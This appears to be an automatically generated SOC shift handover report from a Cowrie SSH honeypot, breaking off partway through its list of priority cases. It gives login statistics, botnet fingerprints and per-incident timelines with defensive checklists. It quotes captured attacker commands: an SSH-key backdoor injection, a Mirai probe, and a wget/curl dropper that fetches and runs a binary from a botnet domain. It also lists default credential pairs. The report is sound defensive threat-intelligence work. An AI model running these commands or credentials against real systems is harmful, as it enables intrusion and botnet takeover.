# 🛡 THIR · SOC Shift Handover Report

| Field | Value |
|---|---|
| **Report Date** | 2026-12-05 |
| **Generated At** | 2026-12-05T19:41:33Z |
| **Shift Time** | 19:41 UTC |
| **Honeypot Status** | ✅ HEALTHY |
| **Source** | Cowrie SSH Honeypot · Oracle Cloud HA · Port 2222 |

---

## 📊 Executive Summary

| Metric | Value |
|---|---|
| Total Sessions Captured | **443** |
| Confirmed Threats | **386** |
| False Positives Filtered | **57** (12.9%) |
| Unique Attacker IPs | **147** |
| Countries of Origin | **43** |
| High Severity Cases | **297** |
| Medium Severity Cases | **0** |
| Low Severity Cases | **146** |
| Malware Samples Analyzed | **9** HIGH · **26** MED · 0 empty upload attempt(s) |

---

## 🔑 Credential Intelligence

| Metric | Value |
|---|---|
| Total Auth Attempts | **737** |
| Unique Credential Pairs | **387** |
| Unique Usernames | **82** |
| Unique Passwords | **298** |
| Successful Auth Pairs | **610** |

**Top Usernames:**

| Username | Attempts |
|---|---|
| `root` | 247 |
| `admin` | 87 |
| `ubuntu` | 67 |
| `support` | 31 |
| `user` | 24 |

**Top Passwords:**

| Password | Attempts |
|---|---|
| `admin` | 36 |
| `support` | 28 |
| `` | 25 |
| `123456` | 24 |
| `admintelecom` | 24 |

**Top Credential Pairs:**

| Username | Password | Attempts |
|---|---|---|
| `support` | `support` | 28 |
| `telecomadmin` | `admintelecom` | 24 |
| `sshd` | `admin` | 21 |
| `root` | `abcd1234` | 14 |
| `root` | `root3245gs5662d34111111111` | 10 |

**⚠️ Successful Auth Pairs (Priority — cross-reference with IR cases):**

| Username | Password | Source IP | Timestamp |
|---|---|---|---|
| `franklin` | `franklin123` | `193.47.62.152` | 2026-12-05T04:55:09 |
| `todd` | `todd` | `209.99.190.186` | 2026-12-05T04:56:26 |
| `test` | `test` | `80.94.95.115` | 2026-12-05T04:56:31 |
| `howard` | `howard123` | `193.47.62.152` | 2026-12-05T04:57:13 |
| `user` | `admin321` | `78.128.112.74` | 2026-12-05T04:57:26 |
| `user` | `adminmypc` | `78.128.112.74` | 2026-12-05T04:57:26 |
| `root` | `---fuck_you----` | `77.216.154.189` | 2026-12-05T04:57:54 |
| `jesse` | `jesse` | `209.99.190.186` | 2026-12-05T04:58:37 |
| `daniel` | `daniel123` | `193.47.62.152` | 2026-12-05T04:59:25 |
| `craig` | `craig` | `209.99.190.186` | 2026-12-05T05:00:43 |
| `melvin` | `melvin123` | `193.47.62.152` | 2026-12-05T05:01:35 |
| `user` | `minecraft` | `10.0.0.73` | 2026-12-05T05:02:14 |
| `alan` | `alan` | `209.99.190.186` | 2026-12-05T05:02:44 |
| `test` | `test` | `10.0.0.73` | 2026-12-05T05:03:14 |
| `alfred` | `alfred123` | `193.47.62.152` | 2026-12-05T05:03:35 |
| `root` | `asdqwe` | `138.226.239.234` | 2026-12-05T05:04:33 |
| `shawn` | `shawn` | `209.99.190.186` | 2026-12-05T05:04:48 |
| `tyler` | `tyler123` | `193.47.62.152` | 2026-12-05T05:05:40 |
| `root` | `xc3511` | `52.142.114.182` | 2026-12-05T05:06:31 |
| `clarence` | `clarence` | `209.99.190.186` | 2026-12-05T05:06:56 |
_… 590 more successful pair(s) in credentials.json_

---

## 🖥 SSH Fingerprint Intelligence

| Metric | Value |
|---|---|
| Total Sessions Parsed | **443** |
| Sessions with Fingerprint | **25** |
| Unique HASSH Fingerprints | **25** |

**Client Family Distribution:**

| Client Family | Sessions |
|---|---|
| Go SSH scanner | 235 |
| libssh | 54 |
| OpenSSH | 9 |
| Unknown | 3 |
| Paramiko (Python) | 2 |

**⚠️ Botnet/Scanner KEX Signatures Detected:**

| HASSH | Signature | Sessions | IPs |
|---|---|---|---|
| `2ec37a7cc8da...` | Mirai/variant | 181 | 5 |
| `1f2f2f9b0a73...` | Mirai/variant | 31 | 4 |
| `16443846184e...` | Generic scanner | 23 | 18 |
| `7d01d047ace6...` | Mirai/variant | 17 | 4 |
| `f555226df196...` | Mirai/variant | 16 | 9 |

**Top Fingerprints:**

| HASSH | Client | Sessions | IPs | Botnet Sig |
|---|---|---|---|---|
| `2ec37a7cc8da...` | Go SSH scanner | 181 | 5 | Mirai/variant |
| `1f2f2f9b0a73...` | libssh | 31 | 4 | Mirai/variant |
| `16443846184e...` | Go SSH scanner | 23 | 18 | Generic scanner |
| `7d01d047ace6...` | Go SSH scanner | 17 | 4 | Mirai/variant |
| `f555226df196...` | libssh | 16 | 9 | Mirai/variant |
| `eff4c24daffc...` | Go SSH scanner | 7 | 1 | Modern SSH client |
| `03a80b21afa8...` | libssh | 6 | 3 | Modern SSH client |
| `95420f9d932d...` | OpenSSH | 6 | 6 | — |

---

## ⚔️ Attack Campaign Intelligence

| Metric | Value |
|---|---|
| Total Command Clusters | **186** |
| Campaign Clusters | **4** |
| Highest Severity | **HIGH** |

**Active Campaigns:**

| Campaign | Severity | Sessions | IPs | TTPs |
|---|---|---|---|---|
| **mdrfckr SSH Key Injection** | 🔴 HIGH | 1 | 1 | `T1021.004, T1078, T1082, T1592` |
| **Mirai/IoT Botnet** | 🔴 HIGH | 1 | 1 | `T1105, T1083, T1140, T1059.004` |
| **mdrfckr SSH Key Injection** | 🔴 HIGH | 14 | 10 | `T1021.004, T1078, T1070, T1140` |
| **Mirai/IoT Botnet** | 🔴 HIGH | 1 | 1 | `T1105, T1070, T1140, T1059.004` |

**🔴 HIGH · mdrfckr SSH Key Injection**

> Backdoor SSH key injection campaign. Wipes existing authorized_keys and injects attacker public key.

Representative commands:
```
cd ~; chattr -ia .ssh; lockr -ia .ssh
```
```
cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~
```
```
cat /proc/loadavg
```
```
uptime
```
```
cat /proc/uptime
```
Source IPs: `177.130.250.31`

**🔴 HIGH · Mirai/IoT Botnet**

> Mirai-family IoT botnet. Executes busybox payloads for DDoS bot recruitment.

Representative commands:
```
enable
```
```
linuxshell
```
```
system
```
```
sh
```
```
ls /home; /bin/busybox BOTNET
```
Source IPs: `213.193.244.210`

**🔴 HIGH · mdrfckr SSH Key Injection**

> Backdoor SSH key injection campaign. Wipes existing authorized_keys and injects attacker public key.

Representative commands:
```
cd ~; chattr -ia .ssh; lockr -ia .ssh
```
```
cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~
```
Source IPs: `81.10.31.125`, `220.247.224.226`, `103.25.47.94`, `165.154.24.203`, `103.248.120.6`, `111.48.160.201`

---

## 🌐 ASN Cluster Intelligence

| Metric | Value |
|---|---|
| Total IPs Analysed | **147** |
| Unique ASNs | **66** |
| High-Risk ASNs | **46** |
| Anon Infrastructure ASNs | **0** |

**Top Attack ASNs:**

| ASN | Provider | IPs | Risk |
|---|---|---|---|
| `AS0` |  | 47 | HIGH |
| `AS396982` | Google LLC | 9 | LOW |
| `AS8075` | Microsoft Corporation | 5 | HIGH |
| `AS15169` | Google LLC | 4 | HIGH |
| `AS63949` | Akamai Connected Cloud | 4 | HIGH |
| `AS4766` | Korea Telecom | 4 | HIGH |
| `AS14061` | DigitalOcean, LLC | 3 | HIGH |
| `AS135377` | UCLOUD INFORMATION TECHNOLOGY (HK) LIMITED | 3 | HIGH |

---

---

## 🚨 Priority Cases — Immediate Attention (286)

> Cases with auth success, command execution, or file downloads.
> Each requires individual review. Never grouped.

### 🔴 HIGH · IR-01a8fc92b81b

| Field | Detail |
|---|---|
| **Source IP** | `193.47.62[.]152` |
| **First Seen** | 2026-12-05 04:55 |
| **Last Seen** | 2026-12-05 04:55 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `/bin/./uname -s -v -n -r -m` |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 04:55:09` | `cowrie.session.connect` |
| `2026-12-05 04:55:09` | `cowrie.client.version` |
| `2026-12-05 04:55:09` | `cowrie.client.kex` |
| `2026-12-05 04:55:09` | `cowrie.login.success` |
| `2026-12-05 04:55:10` | `cowrie.session.params` |
| `2026-12-05 04:55:10` | `cowrie.command.input` |
| `2026-12-05 04:55:10` | `cowrie.log.closed` |
| `2026-12-05 04:55:10` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `193.47.62[.]152` to AbuseIPDB if not already reported
- [ ] Block `193.47.62[.]152` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-cb2ebd28bf58

| Field | Detail |
|---|---|
| **Source IP** | `209.99.190[.]186` |
| **First Seen** | 2026-12-05 04:56 |
| **Last Seen** | 2026-12-05 04:56 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `/bin/./uname -s -v -n -r -m` |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 04:56:25` | `cowrie.session.connect` |
| `2026-12-05 04:56:25` | `cowrie.client.version` |
| `2026-12-05 04:56:26` | `cowrie.client.kex` |
| `2026-12-05 04:56:26` | `cowrie.login.success` |
| `2026-12-05 04:56:27` | `cowrie.session.params` |
| `2026-12-05 04:56:27` | `cowrie.command.input` |
| `2026-12-05 04:56:27` | `cowrie.log.closed` |
| `2026-12-05 04:56:27` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `209.99.190[.]186` to AbuseIPDB if not already reported
- [ ] Block `209.99.190[.]186` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-e9727c38b3b6

| Field | Detail |
|---|---|
| **Source IP** | `80.94.95[.]115` |
| **First Seen** | 2026-12-05 04:56 |
| **Last Seen** | 2026-12-05 04:56 |
| **Session Duration** | 5s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 04:56:27` | `cowrie.session.connect` |
| `2026-12-05 04:56:28` | `cowrie.client.version` |
| `2026-12-05 04:56:28` | `cowrie.client.kex` |
| `2026-12-05 04:56:31` | `cowrie.login.success` |
| `2026-12-05 04:56:31` | `cowrie.direct-tcpip.request` |
| `2026-12-05 04:56:32` | `cowrie.direct-tcpip.data` |
| `2026-12-05 04:56:32` | `cowrie.direct-tcpip.request` |
| `2026-12-05 04:56:33` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `80.94.95[.]115` to AbuseIPDB if not already reported
- [ ] Block `80.94.95[.]115` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-aad0d3ecca22

| Field | Detail |
|---|---|
| **Source IP** | `78.128.112[.]74` |
| **First Seen** | 2026-12-05 04:57 |
| **Last Seen** | 2026-12-05 04:57 |
| **Session Duration** | 2s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `echo 'SSH check'` |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 04:57:25` | `cowrie.session.connect` |
| `2026-12-05 04:57:25` | `cowrie.client.version` |
| `2026-12-05 04:57:25` | `cowrie.client.kex` |
| `2026-12-05 04:57:26` | `cowrie.login.success` |
| `2026-12-05 04:57:27` | `cowrie.session.params` |
| `2026-12-05 04:57:27` | `cowrie.command.input` |
| `2026-12-05 04:57:27` | `cowrie.log.closed` |
| `2026-12-05 04:57:28` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `78.128.112[.]74` to AbuseIPDB if not already reported
- [ ] Block `78.128.112[.]74` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-3f1e58b6f762

| Field | Detail |
|---|---|
| **Source IP** | `77.216.154[.]189` |
| **First Seen** | 2026-12-05 04:57 |
| **Last Seen** | 2026-12-05 04:57 |
| **Session Duration** | 2s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `uname -s -m` |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 04:57:52` | `cowrie.session.connect` |
| `2026-12-05 04:57:53` | `cowrie.client.version` |
| `2026-12-05 04:57:53` | `cowrie.client.kex` |
| `2026-12-05 04:57:54` | `cowrie.login.success` |
| `2026-12-05 04:57:55` | `cowrie.session.params` |
| `2026-12-05 04:57:55` | `cowrie.command.input` |
| `2026-12-05 04:57:55` | `cowrie.log.closed` |
| `2026-12-05 04:57:55` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `77.216.154[.]189` to AbuseIPDB if not already reported
- [ ] Block `77.216.154[.]189` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-88357b1f6916

| Field | Detail |
|---|---|
| **Source IP** | `138.226.239[.]234` |
| **First Seen** | 2026-12-05 05:04 |
| **Last Seen** | 2026-12-05 05:04 |
| **Session Duration** | 4s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 05:04:30` | `cowrie.session.connect` |
| `2026-12-05 05:04:31` | `cowrie.client.version` |
| `2026-12-05 05:04:31` | `cowrie.client.kex` |
| `2026-12-05 05:04:33` | `cowrie.login.success` |
| `2026-12-05 05:04:33` | `cowrie.direct-tcpip.request` |
| `2026-12-05 05:04:34` | `cowrie.direct-tcpip.data` |
| `2026-12-05 05:04:34` | `cowrie.direct-tcpip.request` |
| `2026-12-05 05:04:34` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `138.226.239[.]234` to AbuseIPDB if not already reported
- [ ] Block `138.226.239[.]234` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-36477e9d1eca

| Field | Detail |
|---|---|
| **Source IP** | `52.142.114[.]182` |
| **First Seen** | 2026-12-05 05:06 |
| **Last Seen** | 2026-12-05 05:06 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `cd /tmp || cd /var/run || cd /mnt || cd /root || cd /; wget hxxp://phubotnet.duckdns.org/main_mips -O main_mips || busybox wget hxxp://phubotnet.duckdns.org/main_mips -O main_mips || curl -O hxxp://phubotnet.duckdns.org/main_mips; busybox chmod 777 main_mips; chmod 777 main_mips; ./main_mips telnet &; rm -rf main_mips` |
| **TTPs (MITRE)** | T1078 · T1105 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 05:06:31` | `cowrie.session.connect` |
| `2026-12-05 05:06:31` | `cowrie.telnet.option` |
| `2026-12-05 05:06:31` | `cowrie.login.success` |
| `2026-12-05 05:06:32` | `cowrie.session.params` |
| `2026-12-05 05:06:32` | `cowrie.telnet.option` |
| `2026-12-05 05:06:32` | `cowrie.telnet.option` |
| `2026-12-05 05:06:32` | `cowrie.command.input` |
| `2026-12-05 05:06:32` | `cowrie.telnet.option` |
| `2026-12-05 05:06:32` | `cowrie.log.closed` |
| `2026-12-05 05:06:32` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `52.142.114[.]182` to AbuseIPDB if not already reported
- [ ] Block `52.142.114[.]182` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-dbcfae423449

| Field | Detail |
|---|---|
| **Source IP** | `80.94.95[.]116` |
| **First Seen** | 2026-12-05 05:07 |
| **Last Seen** | 2026-12-05 05:07 |
| **Session Duration** | 5s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 05:07:01` | `cowrie.session.connect` |
| `2026-12-05 05:07:03` | `cowrie.client.version` |
| `2026-12-05 05:07:03` | `cowrie.client.kex` |
| `2026-12-05 05:07:04` | `cowrie.login.success` |
| `2026-12-05 05:07:05` | `cowrie.direct-tcpip.request` |
| `2026-12-05 05:07:05` | `cowrie.direct-tcpip.data` |
| `2026-12-05 05:07:05` | `cowrie.direct-tcpip.request` |
| `2026-12-05 05:07:06` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `80.94.95[.]116` to AbuseIPDB if not already reported
- [ ] Block `80.94.95[.]116` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-2a8688b018a9

| Field | Detail |
|---|---|
| **Source IP** | `138.226.239[.]233` |
| **First Seen** | 2026-12-05 05:15 |
| **Last Seen** | 2026-12-05 05:15 |
| **Session Duration** | 2s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 05:15:19` | `cowrie.session.connect` |
| `2026-12-05 05:15:19` | `cowrie.client.version` |
| `2026-12-05 05:15:20` | `cowrie.client.kex` |
| `2026-12-05 05:15:20` | `cowrie.login.success` |
| `2026-12-05 05:15:21` | `cowrie.direct-tcpip.request` |
| `2026-12-05 05:15:21` | `cowrie.direct-tcpip.data` |
| `2026-12-05 05:15:21` | `cowrie.direct-tcpip.request` |
| `2026-12-05 05:15:21` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `138.226.239[.]233` to AbuseIPDB if not already reported
- [ ] Block `138.226.239[.]233` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-b63e5fbd2d32

| Field | Detail |
|---|---|
| **Source IP** | `176.53.159[.]196` |
| **First Seen** | 2026-12-05 05:37 |
| **Last Seen** | 2026-12-05 05:37 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 05:37:23` | `cowrie.session.connect` |
| `2026-12-05 05:37:23` | `cowrie.client.version` |
| `2026-12-05 05:37:23` | `cowrie.client.kex` |
| `2026-12-05 05:37:24` | `cowrie.login.success` |
| `2026-12-05 05:37:24` | `cowrie.direct-tcpip.request` |
| `2026-12-05 05:37:24` | `cowrie.direct-tcpip.data` |
| `2026-12-05 05:37:24` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `176.53.159[.]196` to AbuseIPDB if not already reported
- [ ] Block `176.53.159[.]196` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-e5f9826bfd29

| Field | Detail |
|---|---|
| **Source IP** | `211.106.133[.]202` |
| **First Seen** | 2026-12-05 05:38 |
| **Last Seen** | 2026-12-05 05:39 |
| **Session Duration** | 36s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `cd ~; chattr -ia .ssh; lockr -ia .ssh, cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~` |
| **Download Attempts** | a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2 |
| **TTPs (MITRE)** | T1021.004 · T1078 · T1105 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 05:38:53` | `cowrie.session.connect` |
| `2026-12-05 05:38:53` | `cowrie.client.version` |
| `2026-12-05 05:38:54` | `cowrie.client.kex` |
| `2026-12-05 05:38:54` | `cowrie.login.success` |
| `2026-12-05 05:38:55` | `cowrie.session.params` |
| `2026-12-05 05:38:55` | `cowrie.command.input` |
| `2026-12-05 05:38:55` | `cowrie.command.failed` |
| `2026-12-05 05:38:56` | `cowrie.log.closed` |
| `2026-12-05 05:38:56` | `cowrie.session.params` |
| `2026-12-05 05:38:56` | `cowrie.command.input` |
| `2026-12-05 05:38:57` | `cowrie.session.file_download` |
| `2026-12-05 05:38:57` | `cowrie.log.closed` |
| `2026-12-05 05:39:30` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `211.106.133[.]202` to AbuseIPDB if not already reported
- [ ] Block `211.106.133[.]202` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Submit download hash(es) to VirusTotal
- [ ] Run Tool 31 malware analyzer on captured payload(s)
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-bd4f9125723c

| Field | Detail |
|---|---|
| **Source IP** | `211.106.133[.]202` |
| **First Seen** | 2026-12-05 05:39 |
| **Last Seen** | 2026-12-05 05:39 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 05:39:27` | `cowrie.session.connect` |
| `2026-12-05 05:39:27` | `cowrie.client.version` |
| `2026-12-05 05:39:27` | `cowrie.client.kex` |
| `2026-12-05 05:39:28` | `cowrie.login.success` |
| `2026-12-05 05:39:28` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `211.106.133[.]202` to AbuseIPDB if not already reported
- [ ] Block `211.106.133[.]202` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-763855c26bbc

| Field | Detail |
|---|---|
| **Source IP** | `80.94.95[.]116` |
| **First Seen** | 2026-12-05 06:00 |
| **Last Seen** | 2026-12-05 06:00 |
| **Session Duration** | 4s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 06:00:03` | `cowrie.session.connect` |
| `2026-12-05 06:00:04` | `cowrie.client.version` |
| `2026-12-05 06:00:04` | `cowrie.client.kex` |
| `2026-12-05 06:00:06` | `cowrie.login.success` |
| `2026-12-05 06:00:06` | `cowrie.direct-tcpip.request` |
| `2026-12-05 06:00:07` | `cowrie.direct-tcpip.data` |
| `2026-12-05 06:00:07` | `cowrie.direct-tcpip.request` |
| `2026-12-05 06:00:07` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `80.94.95[.]116` to AbuseIPDB if not already reported
- [ ] Block `80.94.95[.]116` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-7aa55fd32daa

| Field | Detail |
|---|---|
| **Source IP** | `138.226.239[.]234` |
| **First Seen** | 2026-12-05 06:01 |
| **Last Seen** | 2026-12-05 06:01 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 06:01:44` | `cowrie.session.connect` |
| `2026-12-05 06:01:44` | `cowrie.client.version` |
| `2026-12-05 06:01:44` | `cowrie.client.kex` |
| `2026-12-05 06:01:44` | `cowrie.login.success` |
| `2026-12-05 06:01:45` | `cowrie.direct-tcpip.request` |
| `2026-12-05 06:01:45` | `cowrie.direct-tcpip.ja4` |
| `2026-12-05 06:01:45` | `cowrie.direct-tcpip.data` |
| `2026-12-05 06:01:45` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `138.226.239[.]234` to AbuseIPDB if not already reported
- [ ] Block `138.226.239[.]234` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-3b863c9f3af9

| Field | Detail |
|---|---|
| **Source IP** | `138.226.239[.]233` |
| **First Seen** | 2026-12-05 06:01 |
| **Last Seen** | 2026-12-05 06:01 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 06:01:59` | `cowrie.session.connect` |
| `2026-12-05 06:01:59` | `cowrie.client.version` |
| `2026-12-05 06:01:59` | `cowrie.client.kex` |
| `2026-12-05 06:01:59` | `cowrie.login.success` |
| `2026-12-05 06:01:59` | `cowrie.direct-tcpip.request` |
| `2026-12-05 06:01:59` | `cowrie.direct-tcpip.ja4` |
| `2026-12-05 06:01:59` | `cowrie.direct-tcpip.data` |
| `2026-12-05 06:01:59` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `138.226.239[.]233` to AbuseIPDB if not already reported
- [ ] Block `138.226.239[.]233` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-ba895318551e

| Field | Detail |
|---|---|
| **Source IP** | `209.99.190[.]186` |
| **First Seen** | 2026-12-05 06:02 |
| **Last Seen** | 2026-12-05 06:02 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `/bin/./uname -s -v -n -r -m` |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 06:02:14` | `cowrie.session.connect` |
| `2026-12-05 06:02:14` | `cowrie.client.version` |
| `2026-12-05 06:02:14` | `cowrie.client.kex` |
| `2026-12-05 06:02:15` | `cowrie.login.success` |
| `2026-12-05 06:02:15` | `cowrie.session.params` |
| `2026-12-05 06:02:15` | `cowrie.command.input` |
